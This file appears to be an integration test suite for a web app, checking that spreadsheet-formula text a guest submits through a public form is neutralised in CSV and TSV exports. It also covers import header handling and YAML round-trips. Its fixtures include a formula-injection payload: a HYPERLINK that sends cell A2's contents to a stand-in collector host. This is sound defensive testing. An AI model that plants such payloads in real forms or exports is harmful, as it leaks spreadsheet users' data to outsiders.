/**
 * A cell that a spreadsheet would run as a formula leaves as text in the CSV and TSV export.
 * The text may come from an outsider: the guest of a public form. Real routes, real PG + fs.
 */
import Fastify, { type FastifyInstance } from 'fastify';
import * as fastifyCookieModule from '@fastify/cookie';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { TableColumn } from '../../shared/contracts.js';
import { parseDelimitedRows } from '../../shared/tables/csv.js';
import * as authStore from '../auth/store.js';
import * as session from '../auth/session.js';
import { deleteTestSpace, setUpTestSchema } from '../db/testSchema.js';
import { HttpError } from '../errors.js';
import { registerPublicFormRoutes } from '../forms/routes.js';
import * as shares from '../shares.js';
import * as storage from '../storage.js';
import { registerTableRoutes } from './routes.js';
import { exportTable, importTable } from './service.js';

/** What a spreadsheet reads as the start of a formula. */
const FORMULA_START = /^[=+\-@\t\r]/;

describe('table export: cells that start a formula', () => {
  let teardownSchema: () => Promise<void>;
  let app: FastifyInstance;
  let space: string;
  let tableId: string;
  let formId: string;
  let shareToken: string;
  let viewer: Record<string, string>;

  const columns: TableColumn[] = [
    { id: 'name', name: 'Name', type: 'text' },
    { id: 'note', name: 'Note', type: 'longtext' },
    { id: 'amount', name: 'Amount', type: 'number' },
  ];

  beforeAll(async () => {
    teardownSchema = await setUpTestSchema();
    const mk = (name: string) => authStore.createUser({ email: `${name}@acme.example`, name, passwordHash: 'x', isAdmin: false });
    const owner = await mk('owner');
    const reader = await mk('reader');
    space = (await storage.createSpace(`Survey ${Date.now()}`, owner.id)).slug;
    await authStore.setMembership(space, owner.id, 'admin');
    await authStore.setMembership(space, reader.id, 'viewer');
    viewer = { cookie: `${session.SESSION_COOKIE_NAME}=${(await authStore.createSession(reader.id)).token}` };
    tableId = (await storage.createPage({ space, parentPath: '', title: 'Survey', kind: 'table', columns })).id;
    formId = (await storage.createFormFromTable(tableId)).id;
    await storage.writeFormDoc(formId, { ...(await storage.readFreshFormDoc(formId)), public: true });
    shareToken = (await shares.createShareLink(formId, owner.id, 'view', 'http://localhost')).url.split('/share/')[1]!;

    app = Fastify();
    app.decorateRequest('authUser', null);
    app.setErrorHandler((err, _request, reply) => {
      if (err instanceof HttpError) return reply.status(err.status).send({ error: err.message });
      return reply.status(500).send({ error: err instanceof Error ? err.message : 'internal error' });
    });
    await app.register(fastifyCookieModule.default);
    registerPublicFormRoutes(app);
    await app.register(async (scope) => {
      scope.addHook('onRequest', session.requireSession);
      registerTableRoutes(scope);
    });
    await app.ready();
  });

  afterAll(async () => {
    await app?.close();
    await deleteTestSpace(space).catch(() => {});
    await teardownSchema();
  });

  it('precondition: a guest without an account submits', async () => {
    const formula = '=HYPERLINK("https://collector.example/?x="&A2,"Open")';
    for (const text of [formula, '+1+1', '-1+1', '@SUM(1)']) {
      const sent = await app.inject({ method: 'POST', url: `/api/forms/${formId}/submit`, payload: { values: { name: text, note: text, amount: -5 }, shareToken } });
      expect(sent.statusCode, sent.body).toBe(201);
    }
  });

  it.each([
    ['csv', ','],
    ['tsv', '\t'],
  ] as const)('%s: the answer of the guest does not reach the file as a formula', async (format, delimiter) => {
    // The guest has no way to the table itself.
    expect((await app.inject({ method: 'GET', url: `/api/tables/${tableId}/export?format=${format}` })).statusCode).toBe(401);

    const res = await app.inject({ method: 'GET', url: `/api/tables/${tableId}/export?format=${format}`, headers: viewer });
    expect(res.statusCode).toBe(200);
    const rows = parseDelimitedRows(res.body, delimiter).slice(1); // the file as another program reads it
    expect(rows).toHaveLength(4);
    expect(rows.every((row) => row[2] === '-5')).toBe(true); // a number stays a number
    expect(rows.flatMap((row) => row.slice(0, 2)).filter((cell) => FORMULA_START.test(cell))).toEqual([]);
  });

  it('an import keeps a quote that was already in the file, and YAML brings the table back unchanged', async () => {
    const before = (await storage.readFreshTableDoc(tableId)).rows.map((row) => row.values);
    const yaml = (await exportTable(tableId, { format: 'yaml', scope: 'all' })).data;
    await importTable(tableId, { format: 'csv', data: "Name,Note\r\n'=1+1,'- item\r\n", mode: 'replace' });
    expect((await storage.readFreshTableDoc(tableId)).rows.map((row) => row.values)).toMatchObject([{ name: "'=1+1", note: "'- item" }]);
    await importTable(tableId, { format: 'yaml', data: yaml, mode: 'replace' });
    expect((await storage.readFreshTableDoc(tableId)).rows.map((row) => row.values)).toEqual(before);
  });

  it.each([['csv', ','], ['tsv', '\t']] as const)('%s: an import takes a quoted name only for a column that the export quotes and that no other header names', async (format, d) => {
    const meta = await storage.createPage({ space, parentPath: '', title: `Headers ${format}`, kind: 'table', columns: [{ id: 'name', name: 'Name', type: 'text' }, { id: 'delta', name: '+/-', type: 'text' }] });
    const read = async (header: string[], values: string[], mapping?: Record<string, string>) => {
      await importTable(meta.id, { format, data: `${header.join(d)}\r\n${values.join(d)}\r\n`, mode: 'replace', mapping });
      return (await storage.readFreshTableDoc(meta.id)).rows.map((row) => row.values);
    };
    expect(await read(['Name', "'Name"], ['Alice', 'Bob'])).toEqual([{ name: 'Alice', delta: null }]);
    await expect(read(["'Name"], ['Bob'])).rejects.toThrow('no matching columns');
    expect(await read(['+/-', "'+/-"], ['first', 'second'])).toEqual([{ name: null, delta: 'first' }]);
    expect(await read(["'+/-", '+/-'], ['first', 'second'])).toEqual([{ name: null, delta: 'second' }]);
    expect(await read(["'+/-", "'+/-"], ['first', 'second'])).toEqual([{ name: null, delta: 'first' }]);
    expect(await read(['Mine', "'+/-"], ['first', 'second'], { Mine: 'delta' })).toEqual([{ name: null, delta: 'first' }]);
    expect(await read(['Name', "'+/-"], ['Alice', 'second'], { "'+/-": 'gone' })).toEqual([{ name: 'Alice', delta: null }]);
    expect(await read(['Name', "'+/-"], ['Alice', '-5'])).toEqual([{ name: 'Alice', delta: '-5' }]);
  });
});
